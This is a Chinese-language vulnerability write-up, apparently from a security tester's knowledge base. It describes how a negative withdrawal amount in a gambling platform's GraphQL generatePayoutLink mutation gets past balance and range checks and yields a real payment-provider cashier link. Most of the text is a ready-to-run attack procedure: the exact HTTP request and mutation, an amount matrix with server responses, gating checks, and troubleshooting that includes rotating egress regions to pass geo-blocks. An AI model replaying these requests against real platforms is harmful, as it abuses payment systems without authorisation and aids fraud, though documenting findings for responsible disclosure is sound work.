# GFR 系博彩 GraphQL generatePayoutLink：负数金额绕过余额充足性校验直接签发 PSP 出款收银链接

> 目标形态：GFR 系博彩平台（E_GFR_* / GinApi 错误码族）主子图 `POST /graphql`。
> 与充值侧 kb#577（generateDepositLink 零金额防护）是同一「金额校验只覆盖正数」根因的出款侧镜像；PayoutLinkInput 结构可用 kb#560 的 oracle 一条请求拿全。

## 前置条件
1. 任意已认证玩家会话（本轮为自有自建号 playerId=<PLAYER_ID>；Cookie `paseto=v2.local.<...>` + `auth-token=<uuid>`）。
   会话自建链见 kb#515（REST signup → register token → 307 Set-Cookie）；若该租户注册链已关（kb#565）则用已有自有号。
2. 账号 realBalance.balance=0、提现通道声明 minAmount=0.00 / maxAmount=0.00（EUR）也照样成立 —— 该缺陷**无需余额、无需 KYC、无需邮箱确认**。
3. 出口 IP 在允许地区（否则 403/55B 或 auth.banned_country 类噪声）。

## 同轮门禁（4/4 全绿，排除 WAF/网关伪造 200）
| 请求 | 判据 |
|---|---|
| GET /api/healthz | 200 / 2B `ok` |
| POST /graphql `{"query":"{__typename}"}` | 200 / 31B |
| POST /graphql `{"query":"{__zzNoField<随机>x}"}` | 400 Cannot query field（schema 真解析） |
| POST /graphql `{"query":"{payoutMethods{__typename}}"}`（无 Cookie） | 401 / 167B `extensions.category=security` |

## 基线与通道
```graphql
query {
  playerBalances(bonusBalanceFilter:{all:true}) { realBalance { id balance refundSum } }
  payoutMethods { withdrawMethods { id enabled settings { minAmount{value currencyCode} maxAmount{value currencyCode} } } }
}
```
实测：realBalance.balance=0、currency=EUR；唯一通道 `payment_method:s2p`，minAmount=0.00 / maxAmount=0.00 EUR。
→ 合法金额区间按通道声明为 [0.00, 0.00] 且余额 0，**任何正数金额都应被拒**。

## 漏洞本体：负数金额直接放行
```
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json
Cookie: paseto=<会话>; auth-token=<uuid>

{"query":"mutation WithdrawLink($payoutLink: PayoutLinkInput!){generatePayoutLink(payoutLink:$payoutLink){url type}}",
 "variables":{"payoutLink":{"withdrawMethodId":"<通道id>","amount":<AMOUNT>}}}
```

金额矩阵（每次只改 amount，Float 写数字）：
| amount | 结果 |
|---|---|
| +0.01 | 400 / 184B `payment.balance.insufficient` |
| +0.02 | 400 / 184B 同码 |
| +100 | 400 / 104B 同码 |
| **-0.01** | **200 / 238B 签发 PSP 出款收银链接（type=iframe）** |
| **-1** | **200 / 238B 签发** |
| 1e-9 | 500 / 182B `bcmul()` 解析层（与充值侧同构） |

200 响应形态：
```json
{"data":{"generatePayoutLink":{
  "url":"https://<psp-host>/player/profile-cashier/mcontrol channel<channelRef>?userLang=en&uiBackground=<主题>&partnerReference=<原站域>",
  "type":"iframe"}}}
```
→ 命中判据：负数金额返回 200 且 url 指向真实 PSP 收银域，而同轮正数全部 400 余额不足。
即：金额校验只实现了「正数查余额充足性」，负数直接跳过正数性/区间/余额三重检查。

## 零落地核验（必做，决定影响上限）
每发之后做四读，全部应与变动前基线逐字节相同（实测 6 轮全空）：
- `paymentHistory` 双别名 TYPE_PAYOUT / TYPE_DEPOSIT
- `playerBonusBalanceJournal`
- `playerBalances`

再对**本轮自己签发的引用**做 cancelPayout（raw 与 `transaction:local:<ref>` 两种形态各测）：
- 实测：400 / `payment.transaction.preprocessing_failed` → `message=payment.transaction.unknown`
- 含义：服务端确实按 transactionID 真查库且查无此单 → 站内零 payout 交易落库。

## 影响与边界（如实）
- 坐实：负数金额绕过余额/区间校验，签发**真实 PSP 出款收银链接**（含支付上下文）。
- 不构成：出款单落地 / 真实出款。四读恒空 + cancelPayout 恒 unknown 证明站内未创建 payout 交易，影响限于签发面。
- 证伪条件：若正数金额也 200 签发、或流水出现新记录、或 cancelPayout 返回非 unknown → 出款单真实落地，升级为 high。

## 失败时的常见原因
- 401 / 167B `cat=security`：会话无效，或没带 Cookie（该子图认 Cookie paseto，不认 X-Paseto header）。
- 400 `payment.balance.insufficient`：金额为正且余额不足 —— 这是**对照成功**，不是失败。
- 400 validation 类错误：amount 写成了字符串（Float! 要数字），或字段名拼错。
- 500 `bcmul()`：亚分位数过长（1e-9），落 PHP 解析层，不是业务校验。
- `auth.banned_country` / 403 / 55B：出口地区门禁，换允许地区出口逐请求重试；偶发噪声必须同轮门禁复核后再计入矩阵。
- 通道 id 别硬编码：不同租户/改版会变，先跑上面的 PaymentMethods 查询取真实 id 与区间。

## 纪律
只用自己的账号；cancelPayout 只提交本轮自建引用；不请求 PSP 收银域（链接仅作响应字符串记录）；不充值、不下单、不提现。